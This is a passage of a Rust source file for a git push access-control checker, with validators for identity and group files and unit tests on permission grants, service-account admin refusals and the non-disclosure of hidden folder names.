        _ => return Err(format!("{key} must be a map of name → entry")),
    };
    for (name, entry) in entries {
        let name = name.as_str().unwrap_or_default();
        let Value::Mapping(entry) = entry else {
            return Err(format!("entry \"{name}\" must be a map"));
        };
        match entry.get("type") {
            None => {}
            Some(Value::String(t)) if t == "user" || t == "service" => {}
            Some(_) => return Err(format!("\"{name}\": type must be user or service")),
        }
        // Unknown keys, names, subjects, emails and owners: refused by `Acl::from_files`.
        // `admin` is a legacy flag that grants nothing: repository admins come from the root
        // `.permissions`. Still accepted so that existing directories stay valid.
        match entry.get("admin") {
            None | Some(Value::Bool(_)) => {}
            Some(_) => return Err(format!("\"{name}\": admin must be true or false")),
        }
    }
    Ok(())
}

/// Splits an error prefixed with `/{dir}: <why>` or `/{dir} <scope>: <why>` from `Acl::from_files`.
pub(crate) fn split_folder_error(msg: &str) -> Option<(&str, &str)> {
    let (raw_dir, why) = msg.strip_prefix('/')?.split_once(": ")?;
    let dir = raw_dir
        .strip_suffix(" folder")
        .or_else(|| {
            raw_dir
                .rsplit_once(" files[")
                .and_then(|(prefix, rest)| rest.ends_with(']').then_some(prefix))
        })
        .unwrap_or(raw_dir);
    Some((dir, why))
}

/// Strips the leading `/{dir}: ` from a directory reference error when `user` cannot read `dir`
/// under either base commit H or `acl_before`.
fn sanitize_directory_error(base_acl: &Acl, acl_before: &Acl, user: &str, msg: &str) -> String {
    if let Some((dir, why)) = split_folder_error(msg) {
        if !can_reveal_dir(base_acl, acl_before, user, dir) {
            return why.to_string();
        }
    }
    msg.to_string()
}

/// Folder and explanation of a "service account … cannot have admin" error from `Acl::from_files`.
fn service_admin_error(msg: &str) -> Option<(&str, &str)> {
    let (dir, why) = split_folder_error(msg)?;
    (why.starts_with("service account") && why.ends_with("cannot have admin")).then_some((dir, why))
}

/// Group name referenced by `service account "…" in group "@<name>" cannot have admin`.
fn service_admin_group(why: &str) -> Option<&str> {
    let rest = why.split_once(" in group \"@")?.1;
    rest.split_once('"').map(|(group, _)| group)
}

/// The directory present in a rights state (the current one when there is none).
fn directory_in(rights: &BTreeMap<String, RightsText>) -> &'static str {
    if rights.contains_key(USERS_PATH) && !rights.contains_key(IDENTITIES_PATH) {
        USERS_PATH
    } else {
        IDENTITIES_PATH
    }
}

pub(crate) fn validate_group(name: &str, map: &Map) -> Result<(), String> {
    if name == ALL_GROUP {
        return Err("group \"all\" is built-in, remove .org/groups/all.yaml".into());
    }
    if !is_group_name(name) {
        return Err("invalid group name".into());
    }
    check_keys(map, &["version", "members"])?;
    check_version(map, 1)?;
    let members = id_list(map, "members", false)?;
    let mut seen = BTreeSet::new();
    for m in &members {
        if m.starts_with('@') {
            return Err(format!("nested group not allowed \"{m}\""));
        }
        if !is_person_id(m) {
            return Err(format!("invalid principal \"{m}\" (lowercase only)"));
        }
        if !seen.insert(m) {
            return Err(format!("duplicate identifier \"{m}\""));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn side_branch_policy_rejects_org_and_empty_hidden_set_is_not_touched() {
        assert!(side_branch_policy_path(".org/"));
        let hidden: BTreeSet<&str> = BTreeSet::new();
        assert!(!touches_hidden(&hidden, "private.txt"));
        let interleaved = BTreeSet::from(["docs-archive", "docs/secret"]);
        assert!(touches_hidden(&interleaved, "docs"));
    }

    /// Directory of the fixture.
    fn users_yaml(names: &[&str]) -> String {
        let mut out = String::from("version: 2\nusers:\n");
        for (i, n) in names.iter().enumerate() {
            out.push_str(&format!("  {n}:\n    sub: user_{i}\n"));
        }
        out
    }
    /// Root rules of the fixture: antoine and etienne are the repository admins.
    const ROOT: &str =
        "version: 2\ngrants:\n  \"@all\": read\n  antoine: admin\n  etienne: admin\n";
    const NAMES: &[&str] = &[
        "alice",
        "antoine",
        "bob",
        "carole",
        "claire",
        "etienne",
        "julien",
        "prestataire",
    ];

    /// Reference fixture from tests/e2e/SCENARIOS.md (rules only).
    fn rights() -> BTreeMap<String, String> {
        let perms = |grants: &str, inherit: bool| {
            format!(
                "version: 2\n{}grants:\n{grants}",
                if inherit { "" } else { "inherit: false\n" }
            )
        };
        [
            (".org/users.yaml", users_yaml(NAMES)),
            (
                ".org/groups/dev.yaml",
                "version: 1\nmembers:\n  - alice\n  - bob\n  - prestataire\n".into(),
            ),
            (
                ".org/groups/rh.yaml",
                "version: 1\nmembers:\n  - carole\n  - claire\n".into(),
            ),
            (
                ".org/groups/rh-directors.yaml",
                "version: 1\nmembers:\n  - carole\n".into(),
            ),
            (
                ".org/groups/managers.yaml",
                "version: 1\nmembers:\n  - alice\n  - julien\n".into(),
            ),
            (".permissions", ROOT.into()),
            (
                "company-brain/.permissions",
                perms("  \"@dev\": write\n", true),
            ),
            (
                "dev/.permissions",
                perms("  \"@dev\": write\n  alice: admin\n", true),
            ),
            ("dev/archives/.permissions", perms("  bob: read\n", true)),
            (
                "rh/.permissions",
                perms(
                    "  \"@all\": read\n  \"@rh\": write\n  \"@rh-directors\": admin\n",
                    true,
                ),
            ),
            (
                "rh/direction/.permissions",
                perms("  \"@rh-directors\": admin\n", false),
            ),
            (
                "rh/direction/annonce-publique/.permissions",
                perms("  \"@managers\": read\n  \"@rh-directors\": admin\n", false),
            ),
            (
                "rh/archives/confidentiel/.permissions",
                perms("  \"@rh-directors\": admin\n", false),
            ),
            ("users/alice/.permissions", perms("  alice: admin\n", false)),
            ("users/bob/.permissions", perms("  bob: admin\n", false)),
            (
                "juridique/.permissions",
                perms("  \"@managers\": read\n", false),
            ),
        ]
        .into_iter()
        .map(|(p, t)| (p.to_string(), t))
        .collect()
    }

    fn paths() -> Vec<String> {
        let mut p: Vec<String> = rights().keys().cloned().collect();
        p.extend(
            [
                "README.md",
                "company-brain/SKILL.md",
                "dev/choix-tech.md",
                "dev/notes.md",
                "dev/sous-dossier/guide.md",
                "dev/archives/2025.md",
                "rh/politique-rh.md",
                "rh/note-interne.md",
                "rh/direction/grille-salaires.md",
                "rh/direction/annonce-publique/communique.md",
                "rh/archives/2025.md",
                "rh/archives/confidentiel/audit.md",
                "users/alice/notes.md",
                "users/bob/notes.md",
                "juridique/statuts.md",
            ]
            .map(String::from),
        );
        p
    }

    struct Fx {
        rights: BTreeMap<String, String>,
        acl: Acl,
        paths: Vec<String>,
    }

    fn fx() -> Fx {
        let rights = rights();
        let acl = Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
        Fx {
            rights,
            acl,
            paths: paths(),
        }
    }

    fn blob(oid: &str, text: Option<&str>) -> Entry {
        Entry {
            mode: 0o100644,
            oid: oid.into(),
            size: text.map_or(10, |t| t.len() as u64),
            text: text.map(String::from),
        }
    }
    fn add(path: &str, oid: &str) -> Change {
        let text = needs_text(path).then_some("version: 2\n");
        Change {
            path: path.into(),
            old: None,
            new: Some(blob(oid, text)),
        }
    }
    fn add_text(path: &str, text: &str) -> Change {
        Change {
            path: path.into(),
            old: None,
            new: Some(blob("n", Some(text))),
        }
    }
    fn modify(path: &str) -> Change {
        Change {
            path: path.into(),
            old: Some(blob("o", None)),
            new: Some(blob("n", None)),
        }
    }
    fn modify_text(path: &str, text: &str) -> Change {
        Change {
            path: path.into(),
            old: Some(blob("o", None)),
            new: Some(blob("n", Some(text))),
        }
    }
    fn del(path: &str, oid: &str) -> Change {
        Change {
            path: path.into(),
            old: Some(blob(oid, None)),
            new: None,
        }
    }
    fn commit(changes: Vec<Change>) -> PushCommit {
        PushCommit {
            id: "c".into(),
            changes,
        }
    }

    fn check(f: &Fx, user: &str, commits: Vec<PushCommit>) -> Vec<(String, Code)> {
        let ctx = PushContext {
            user,
            base: &f.acl,
            base_rights: &f.rights,
            upstream_paths: &f.paths,
            max_file_bytes: 1000,
        };
        check_push(&ctx, &commits)
            .into_iter()
            .map(|r| (r.path, r.code))
            .collect()
    }
    fn lines(f: &Fx, user: &str, commits: Vec<PushCommit>) -> Vec<String> {
        let ctx = PushContext {
            user,
            base: &f.acl,
            base_rights: &f.rights,
            upstream_paths: &f.paths,
            max_file_bytes: 1000,
        };
        render_refusals(&check_push(&ctx, &commits))
    }
    fn one(p: &str, c: Code) -> Vec<(String, Code)> {
        vec![(p.to_string(), c)]
    }
    use Code::*;

    /// The fixture's directory in the `.org/identities.yaml` format, plus service accounts.
    fn identities_yaml(services: &str) -> String {
        users_yaml(NAMES).replace("version: 2\nusers:", "version: 3\nidentities:") + services
    }

    #[test]
    fn identities_directory_replaces_users_and_holds_service_accounts() {
        let f = fx();
        let bot = "  agent-ci:\n    type: service\n    owner: etienne\n    sub: mch_1\n";
        // Renaming users.yaml to identities.yaml in one commit is accepted.
        let rename = vec![commit(vec![
            del(".org/users.yaml", "a"),
            add_text(".org/identities.yaml", &identities_yaml(bot)),
        ])];
        assert_eq!(lines(&f, "antoine", rename), Vec::<String>::new());
        // Both at once: refused.
        let both = vec![commit(vec![add_text(
            ".org/identities.yaml",
            &identities_yaml(""),
        )])];
        let r = lines(&f, "antoine", both);
        assert!(
            r.iter()
                .any(|l| l.contains("replaced by .org/identities.yaml")),
            "{r:?}"
        );
        // The legacy `admin: true` flag is accepted, even on a service account: it grants nothing.
        assert_eq!(
            lines(
                &f,
                "antoine",
                vec![commit(vec![
                    del(".org/users.yaml", "a"),
                    add_text(
                        ".org/identities.yaml",
                        &identities_yaml(&format!("{bot}    admin: true\n")),
                    ),
                ])],
            ),
            Vec::<String>::new()
        );
        // The former agents file is refused: service accounts live in the directory.
        assert_eq!(
            lines(
                &f,
                "antoine",
                vec![commit(vec![add_text(
                    ".org/agents.yaml",
                    "version: 1\nagents: {}\n"
                )])]
            ),
            vec!["git-acl: denied: .org/agents.yaml: format: file not allowed in .org/"]
        );
        // A service account never gets admin on a folder.
        let r = lines(
            &f,
            "antoine",
            vec![commit(vec![
                del(".org/users.yaml", "a"),
                add_text(".org/identities.yaml", &identities_yaml(bot)),
                modify_text(
                    ".permissions",
                    "version: 2\ngrants:\n  \"@all\": read\n  agent-ci: admin\n",
                ),
            ])],
        );
        assert!(
            r.iter()
                .any(|l| l.contains(".permissions: format:") && l.contains("cannot have admin")),
            "{r:?}"
        );
    }

    #[test]
    fn users_directory_is_pushable_only_when_complete() {
        let f = fx();
        let admin = "antoine";
        let mut more = NAMES.to_vec();
        more.push("zoe");
        let ok = users_yaml(&more);
        assert_eq!(
            check(
                &f,
                admin,
                vec![commit(vec![modify_text(".org/users.yaml", &ok)])]
            ),
            vec![]
        );
        // A name cited by the rules is missing: refused, the head would be unreadable (503).
        let partial = users_yaml(
            &NAMES
                .iter()
                .copied()
                .filter(|n| *n != "bob")
                .collect::<Vec<_>>(),
        );
        let r = lines(
            &f,
            admin,
            vec![commit(vec![modify_text(".org/users.yaml", &partial)])],
        );
        assert!(r.iter().any(|l| l.contains("\"bob\" missing")), "{r:?}");
        // The repository admins are named by the root rules, not by the directory: a directory
        // without any `admin: true` is fine.
        assert!(!ok.contains("admin"));
        // Old format: refused.
        let r = lines(
            &f,
            admin,
            vec![commit(vec![modify_text(
                ".org/users.yaml",
                &ok.replace("version: 2", "version: 1"),
            )])],
        );
        assert!(r.iter().any(|l| l.contains("version must be 2")), "{r:?}");
        // Only a repository admin writes the directory.
        assert!(!check(
            &f,
            "bob",
            vec![commit(vec![modify_text(".org/users.yaml", &ok)])]
        )
        .is_empty());
        // The legacy .org/admins.yaml is no longer a rights file.
        assert_eq!(
            lines(
                &f,
                admin,
                vec![commit(vec![add_text(
                    ".org/admins.yaml",
                    "version: 1\nadmins:\n  - bob\n"
                )])]
            ),
            vec!["git-acl: denied: .org/admins.yaml: format: file not allowed in .org/"]
        );
    }

    #[test]
    fn the_last_repository_admin_cannot_be_removed() {
        let f = fx();
        let refused = || vec![format!("git-acl: denied: .permissions: format: {NO_ADMIN}")];
        // Root rules without any admin grant: refused.
        assert_eq!(
            lines(
                &f,
                "antoine",
                vec![commit(vec![modify_text(
                    ".permissions",
                    "version: 2\ngrants:\n  \"@all\": read\n"
                )])]
            ),
            refused()
        );
        // Admin only to a service account: refused (a service account never holds admin).
        let bot = "  agent-ci:\n    type: service\n    owner: etienne\n    sub: mch_1\n";
        let r = lines(
            &f,
            "antoine",
            vec![commit(vec![
                del(".org/users.yaml", "a"),
                add_text(".org/identities.yaml", &identities_yaml(bot)),
                modify_text(
                    ".permissions",
                    "version: 2\ngrants:\n  \"@all\": read\n  agent-ci: admin\n",
                ),
            ])],
        );
        assert!(r.iter().any(|l| l.contains("cannot have admin")), "{r:?}");
        // Emptying the group that carries the only admin grant: refused on the root rules.
        let ops = "version: 1\nmembers:\n  - antoine\n";
        let via_group = "version: 2\ngrants:\n  \"@all\": read\n  \"@ops\": admin\n";
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![
                add_text(".org/groups/ops.yaml", ops),
                modify_text(".permissions", via_group),
            ])]
        )
        .is_empty());
        let mut g = fx();
        g.rights.insert(".org/groups/ops.yaml".into(), ops.into());
        g.rights.insert(".permissions".into(), via_group.into());
        g.acl = Acl::from_files(g.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
        assert!(g.acl.is_admin("antoine") && !g.acl.is_admin("etienne"));
        assert_eq!(
            lines(
                &g,
                "antoine",
                vec![commit(vec![modify_text(
                    ".org/groups/ops.yaml",
                    "version: 1\nmembers: []\n"
                )])]
            ),
            refused()
        );
        // Handing the role over to someone else is fine.
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![modify_text(
                ".permissions",
                "version: 2\ngrants:\n  \"@all\": read\n  claire: admin\n"
            )])]
        )
        .is_empty());
        // A push that touches neither the root rules nor .org/ is never refused for this, even
        // on a base without any admin.
        let mut h = fx();
        h.rights.insert(
            ".permissions".into(),
            "version: 2\ngrants:\n  \"@all\": read\n".into(),
        );
        h.acl = Acl::from_files(h.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
        assert!(h.acl.admins.is_empty());
        assert!(check(&h, "bob", vec![commit(vec![add("dev/nouveau.md", "x")])]).is_empty());
        assert!(check(
            &h,
            "alice",
            vec![commit(vec![add_text(
                "dev/secret/.permissions",
                "version: 2\ninherit: false\ngrants:\n  alice: admin\n"
            )])]
        )
        .is_empty());
    }

    #[test]
    fn additions() {
        let f = fx();
        for (u, p) in [
            ("bob", "dev/nouveau.md"),
            ("bob", "dev/sous-dossier/tuto.md"),
            ("bob", "dev/sprint-1/plan.md"),
            ("bob", "dev/archives/2026.md"),
            ("alice", "dev/adr.md"),
            ("carole", "rh/direction/budget.md"),
            ("alice", "users/alice/todo.md"),
            ("antoine", "note-racine.md"),
            ("antoine", "rh/x.md"),
        ] {
            assert!(
                check(&f, u, vec![commit(vec![add(p, "x")])]).is_empty(),
                "{u} {p}"
            );
        }
        for (u, p) in [
            ("alice", "note-racine.md"),
            ("zoe", "note-racine.md"),
            ("bob", "rh/intrus.md"),
            ("julien", "dev/intrus.md"),
            ("zoe", "company-brain/intrus.md"),
            ("bob", "rh/nimportequoi/x.md"),
            ("bob", "rh/direction/x.md"),
            ("alice", "users/bob/x.md"),
            ("claire", "rh/direction/x.md"),
            // A repository admin writes only where the rules let them: juridique/ and
            // rh/direction/ do not inherit the root grants.
            ("antoine", "juridique/annexe.md"),
            ("etienne", "rh/direction/x.md"),
        ] {
            assert_eq!(
                check(&f, u, vec![commit(vec![add(p, "x")])]),
                one(p, Unauthorized),
                "{u} {p}"
            );
        }
        assert_eq!(
            lines(&f, "bob", vec![commit(vec![add("rh/nimportequoi/x.md", "x")])]),
            vec!["git-acl: denied: rh/nimportequoi/x.md: unauthorized: write not allowed on this path"]
        );
    }

    #[test]
    fn permissions_and_org_rights() {
        let f = fx();
        let p = "version: 2\ninherit: false\ngrants:\n  alice: admin\n";
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![add_text("dev/secret/.permissions", p)])]
            ),
            one("dev/secret/.permissions", Unauthorized)
        );
        assert!(check(
            &f,
            "alice",
            vec![commit(vec![add_text("dev/secret/.permissions", p)])]
        )
        .is_empty());
        let g = "version: 1\nmembers:\n  - julien\n";
        assert_eq!(
            check(
                &f,
                "carole",
                vec![commit(vec![add_text(".org/groups/ops.yaml", g)])]
            ),
            one(".org/groups/ops.yaml", Unauthorized)
        );
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![add_text(".org/groups/ops.yaml", g)])]
        )
        .is_empty());
        assert_eq!(
            lines(&f, "antoine", vec![commit(vec![add_text(".org/groups/all.yaml", g)])]),
            vec!["git-acl: denied: .org/groups/all.yaml: format: group \"all\" is built-in, remove .org/groups/all.yaml"]
        );
        // M11: roles evaluated at H, even if an earlier commit in the push grants admin.
        let elev = "version: 2\ngrants:\n  \"@all\": read\n  \"@rh\": write\n  \"@rh-directors\": admin\n  claire: admin\n";
        assert_eq!(
            check(
                &f,
                "claire",
                vec![
                    commit(vec![modify_text("rh/.permissions", elev)]),
                    commit(vec![add_text("rh/prive/.permissions", p)]),
                ]
            ),
            vec![
                ("rh/.permissions".to_string(), Unauthorized),
                ("rh/prive/.permissions".to_string(), Unauthorized)
            ]
        );
    }

    #[test]
    fn deletions() {
        let f = fx();
        assert!(check(&f, "bob", vec![commit(vec![del("dev/notes.md", "a")])]).is_empty());
        assert!(check(
            &f,
            "carole",
            vec![commit(vec![del("rh/direction/grille-salaires.md", "a")])]
        )
        .is_empty());
        // S07: deleting a visible file next to a hidden subfolder.
        assert!(check(
            &f,
            "claire",
            vec![commit(vec![del("rh/archives/2025.md", "a")])]
        )
        .is_empty());
        assert_eq!(
            check(
                &f,
                "alice",
                vec![commit(vec![del(
                    "rh/direction/annonce-publique/communique.md",
                    "a"
                )])]
            ),
            one("rh/direction/annonce-publique/communique.md", Unauthorized)
        );
        assert_eq!(
            check(&f, "bob", vec![commit(vec![del("dev/.permissions", "a")])]),
            one("dev/.permissions", Unauthorized)
        );
        assert!(check(
            &f,
            "carole",
            vec![commit(vec![del("rh/direction/.permissions", "a")])]
        )
        .is_empty());
        assert_eq!(
            lines(
                &f,
                "antoine",
                vec![commit(vec![del(".org/users.yaml", "a")])]
            ),
            vec!["git-acl: denied: .org/users.yaml: format: .org/identities.yaml is required"]
        );
        assert_eq!(
            lines(&f, "antoine", vec![commit(vec![del(".org/groups/dev.yaml", "a")])]),
            vec!["git-acl: denied: .org/groups/dev.yaml: format: group \"dev\" is still used by company-brain/.permissions"]
        );
    }

    #[test]
    fn modifications_and_all_or_nothing() {
        let f = fx();
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![
                modify("dev/notes.md"),
                modify("rh/politique-rh.md")
            ])]
        )
        .is_empty());
        assert_eq!(
            lines(
                &f,
                "carole",
                vec![commit(vec![modify("rh/politique-rh.md"), modify("rh/direction/grille-salaires.md")])]
            ),
            vec!["git-acl: denied: rh/direction/grille-salaires.md: different-readers: split this commit by folder; to move a file, rename it alone (git mv) then edit it in a following commit"]
        );
        assert!(check(
            &f,
            "carole",
            vec![
                commit(vec![modify("rh/politique-rh.md")]),
                commit(vec![modify("rh/direction/grille-salaires.md")])
            ]
        )
        .is_empty());
        // M07: never different-readers when any path is unauthorized.
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![
                    modify("dev/notes.md"),
                    modify("rh/politique-rh.md")
                ])]
            ),
            one("rh/politique-rh.md", Unauthorized)
        );
        assert_eq!(
            check(
                &f,
                "claire",
                vec![
                    commit(vec![modify("rh/note-interne.md")]),
                    commit(vec![modify("dev/notes.md")]),
                    commit(vec![modify("rh/politique-rh.md")]),
                ]
            ),
            one("dev/notes.md", Unauthorized)
        );
    }

    #[test]
    fn empty_commits_are_refused_for_readers_writers_and_services() {
        let f = fx();
        let mut c = commit(vec![]);
        c.id = "0123456789abcdef0123456789abcdef01234567".into();
        for user in ["julien", "bob"] {
            let r = lines(&f, user, vec![c.clone()]);
            assert_eq!(r.len(), 1, "{user}: {r:?}");
            assert!(r[0].contains("commit 01234567"), "{user}: {r:?}");
            assert!(r[0].contains("empty-commit"), "{user}: {r:?}");
            assert!(r[0].contains("gitfacet.com/docs"), "{user}: {r:?}");
            assert!(r[0].contains("git fetch --refetch"), "{user}: {r:?}");
        }

        let mut rights = rights();
        rights.remove(".org/users.yaml");
        rights.insert(
            ".org/identities.yaml".into(),
            identities_yaml("  agent-ci:\n    type: service\n    sub: mch_1\n"),
        );
        let service = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            paths: paths(),
            rights,
        };
        let r = lines(&service, "agent-ci", vec![c]);
        assert_eq!(r.len(), 1, "{r:?}");
        assert!(r[0].contains("empty-commit"), "{r:?}");

        // A writer's ordinary non-empty commit still passes the empty-commit guard.
        assert!(check(&f, "bob", vec![commit(vec![modify("dev/notes.md")])]).is_empty());
    }

    #[test]
    fn repository_admin_offboarding_can_update_acl_metadata_atomically() {
        let mut rights = rights();
        rights.insert(
            "ops/.permissions".into(),
            "version: 2\ninherit: false\ngrants:\n  etienne: admin\n  prestataire: read\n".into(),
        );
        let mut paths = paths();
        paths.extend(["ops/.permissions".into(), "ops/runbook.md".into()]);
        let ops_fx = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights,
            paths,
        };
        let offboard = commit(vec![
            modify_text(
                ".org/groups/dev.yaml",
                "version: 1\nmembers:\n  - alice\n  - bob\n",
            ),
            modify_text(
                ".org/users.yaml",
                &users_yaml(&[
                    "alice", "antoine", "bob", "carole", "claire", "etienne", "julien",
                ]),
            ),
            modify_text(
                ".permissions",
                "version: 2\ngrants:\n  \"@all\": read\n  antoine: admin\n",
            ),
            modify_text(
                "ops/.permissions",
                "version: 2\ninherit: false\ngrants:\n  etienne: admin\n",
            ),
        ]);
        assert!(check(&ops_fx, "etienne", vec![offboard]).is_empty());
    }

    #[test]
    fn atomic_acl_commit_cannot_rewrite_unowned_closed_folder() {
        let f = fx();
        let attempt = commit(vec![
            modify_text(".org/users.yaml", &users_yaml(NAMES)),
            modify_text(
                "rh/direction/.permissions",
                "version: 2\ninherit: false\ngrants:\n  etienne: admin\n  carole: admin\n",
            ),
        ]);
        assert_eq!(
            check(&f, "etienne", vec![attempt]),
            one("rh/direction/.permissions", Unauthorized)
        );
    }

    #[test]
    fn atomic_acl_commit_still_rejects_case_collision() {
        let f = fx();
        let attempt = commit(vec![
            modify_text(".org/users.yaml", &users_yaml(NAMES)),
            add_text(
                "Dev/.permissions",
                "version: 2\ngrants:\n  \"@all\": read\n",
            ),
        ]);
        assert_eq!(
            check(&f, "etienne", vec![attempt]),
            one("Dev/.permissions", Unauthorized)
        );
    }

    #[test]
    fn service_account_admin_via_named_group_is_refused() {
        let bot = "  agent-ci:\n    type: service\n    owner: etienne\n    sub: mch_1\n";
        let mut rights = rights();
        rights.remove(".org/users.yaml");
        rights.insert(".org/identities.yaml".into(), identities_yaml(bot));
        rights.insert(
            ".org/groups/ci-team.yaml".into(),
            "version: 1\nmembers:\n  - bob\n  - agent-ci\n".into(),
        );
        rights.insert(
            ".org/groups/ops-admin.yaml".into(),
            "version: 1\nmembers:\n  - alice\n".into(),
        );
        rights.insert(
            "dev/.permissions".into(),
            "version: 2\ngrants:\n  \"@dev\": write\n  alice: admin\n  \"@ops-admin\": admin\n"
                .into(),
        );
        let mut all_paths = paths();
        all_paths.extend([
            ".org/groups/ci-team.yaml".into(),
            ".org/groups/ops-admin.yaml".into(),
        ]);
        let svc_fx = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights,
            paths: all_paths,
        };

        // Granting admin to a named group that already includes a service account is refused.
        let r = lines(
            &svc_fx,
            "antoine",
            vec![commit(vec![modify_text(
                ".permissions",
                "version: 2\ngrants:\n  \"@all\": read\n  antoine: admin\n  \"@ci-team\": admin\n",
            )])],
        );
        assert!(
            r.iter()
                .any(|l| l.contains(".permissions: format:") && l.contains("cannot have admin")),
            "{r:?}"
        );

        // Adding a service account to a group that already holds admin on a folder is refused.
        let r = lines(
            &svc_fx,
            "antoine",
            vec![commit(vec![modify_text(
                ".org/groups/ops-admin.yaml",
                "version: 1\nmembers:\n  - alice\n  - agent-ci\n",
            )])],
        );
        assert!(
            r.iter().any(|l| {
                l.contains("dev/.permissions: format:") && l.contains("cannot have admin")
            }),
            "{r:?}"
        );

        // `@all: admin` stays accepted and caps service accounts at `write` upon resolution.
        let with_all_admin = "version: 2\ngrants:\n  \"@all\": admin\n  antoine: admin\n";
        assert!(check(
            &svc_fx,
            "antoine",
            vec![commit(vec![modify_text(".permissions", with_all_admin)])]
        )
        .is_empty());
        let mut updated_rights = svc_fx.rights.clone();
        updated_rights.insert(".permissions".into(), with_all_admin.into());
        let resolved =
            Acl::from_files(updated_rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
        assert_eq!(resolved.dir_role("agent-ci", ""), Some(Role::Write));
        assert_eq!(resolved.dir_role("bob", ""), Some(Role::Admin));
    }

    #[test]
    fn hidden_folder_name_never_leaks_on_group_service_admin_refusal() {
        let bot = "  agent-ci:\n    type: service\n    owner: etienne\n    sub: mch_1\n";
        let mut rights = rights();
        rights.remove(".org/users.yaml");
        rights.insert(".org/identities.yaml".into(), identities_yaml(bot));
        let svc_fx = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights,
            paths: paths(),
        };
        assert_eq!(svc_fx.acl.dir_role("antoine", "rh/direction"), None);

        let r = lines(
            &svc_fx,
            "antoine",
            vec![commit(vec![modify_text(
                ".org/groups/rh-directors.yaml",
                "version: 1\nmembers:\n  - carole\n  - agent-ci\n",
            )])],
        );
        assert!(
            r.iter().any(|l| {
                l.contains(".org/groups/rh-directors.yaml: format:")
                    && l.contains("cannot have admin")
            }),
            "{r:?}"
        );
        for line in &r {
            assert!(!line.contains("direction"), "{line}");
        }
    }

    #[test]
    fn hidden_folder_name_never_leaks_on_missing_identity_refusal() {
        let f = fx();
        assert_eq!(f.acl.dir_role("antoine", "users/alice"), None);

        let r = lines(
            &f,
            "antoine",
            vec![commit(vec![
                modify_text(
                    ".org/users.yaml",
                    &users_yaml(&[
                        "antoine",
                        "bob",
                        "carole",
                        "claire",
                        "etienne",
                        "julien",
                        "prestataire",
                    ]),
                ),
                modify_text(
                    ".org/groups/dev.yaml",
                    "version: 1\nmembers:\n  - bob\n  - prestataire\n",
                ),
                modify_text(
                    ".org/groups/managers.yaml",
                    "version: 1\nmembers:\n  - julien\n",
                ),
                modify_text(
                    "dev/.permissions",
                    "version: 2\ninherit: true\ngrants:\n  \"@dev\": write\n",
                ),
            ])],
        );
        assert!(
            r.iter().any(|l| {
                l.contains(".org/users.yaml: format:")
                    && l.contains("\"alice\" missing from .org/users.yaml")
            }),
            "{r:?}"
        );
        for line in &r {
            assert!(!line.contains("users/alice"), "{line}");
        }
    }

    #[test]
    fn hidden_folder_name_never_leaks_on_group_deletion_refusal() {
        let mut rights = rights();
        rights.insert(
            ".org/groups/secret-ops.yaml".into(),
            "version: 1\nmembers:\n  - carole\n".into(),
        );
        rights.insert(
            "rh/direction/.permissions".into(),
            "version: 2\ninherit: false\ngrants:\n  \"@secret-ops\": admin\n".into(),
        );
        let mut all_paths = paths();
        all_paths.push(".org/groups/secret-ops.yaml".into());
        let fx = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights,
            paths: all_paths,
        };
        assert_eq!(fx.acl.dir_role("antoine", "rh/direction"), None);

        let r = lines(
            &fx,
            "antoine",
            vec![commit(vec![del(".org/groups/secret-ops.yaml", "a")])],
        );
        assert!(
            r.iter().any(|l| {
                l.contains(".org/groups/secret-ops.yaml: format:")
                    && l.contains("group \"secret-ops\" is still used by a permissions file")
            }),
            "{r:?}"
        );
        for line in &r {
            assert!(!line.contains("direction"), "{line}");
        }
    }

    #[test]
    fn refusal_attributes_offending_commit_in_multi_commit_push() {
        let f = fx();
        let sha1 = "1111111111111111111111111111111111111111";
        let sha2 = "2222222222222222222222222222222222222222";
        let mut commit1 = commit(vec![modify_text(
            "dev/.permissions",
            "version: 2\ninherit: true\ngrants:\n  \"@dev\": write\n  alice: admin\n  bob: read\n",
        )]);
        commit1.id = sha1.into();
        let mut commit2 = commit(vec![modify_text(
            "dev/.permissions",
            "version: 2\nfoo: bar\n",
        )]);
        commit2.id = sha2.into();

        let out = lines(&f, "alice", vec![commit1, commit2]);
        assert_eq!(out.len(), 1, "{out:?}");
        assert!(
            out[0].contains(&format!("commit {}", &sha2[..8])),
            "{out:?}"
        );
        assert!(!out[0].contains(&sha1[..8]), "{out:?}");
    }

    #[test]
    fn strict_format_of_permissions() {
        let f = fx();
        let push = |text: &str| {
            let ctx = PushContext {
                user: "alice",
                base: &f.acl,
                base_rights: &f.rights,
                upstream_paths: &f.paths,
                max_file_bytes: 1000,
            };
            check_push(&ctx, &[commit(vec![modify_text("dev/.permissions", text)])])
        };
        let msg = |text: &str| {
            // An undeclared name is also refused on .org/users.yaml: only the file's own refusal.
            let r: Vec<_> = push(text)
                .into_iter()
                .filter(|r| r.path == "dev/.permissions")
                .collect();
            assert_eq!(r.len(), 1, "{text}: {r:?}");
            assert_eq!(r[0].code, Format, "{text}");
            r[0].explanation.clone()
        };
        assert!(msg("version: 2\ngrants: [\n").starts_with("invalid YAML"));
        assert_eq!(msg("version: 2\nfoo: bar\n"), "unknown key \"foo\"");
        assert!(
            msg("version: 2\nfiles:\n  a.md:\n    inherit: false\n").starts_with("key \"files\"")
        );
        assert_eq!(
            msg("version: 2\ngrants:\n  bob: owner\n"),
            "unknown role \"owner\" (read, write, or admin)"
        );
        assert_eq!(
            msg("version: 2\ngrants:\n  \"@fantome\": read\n"),
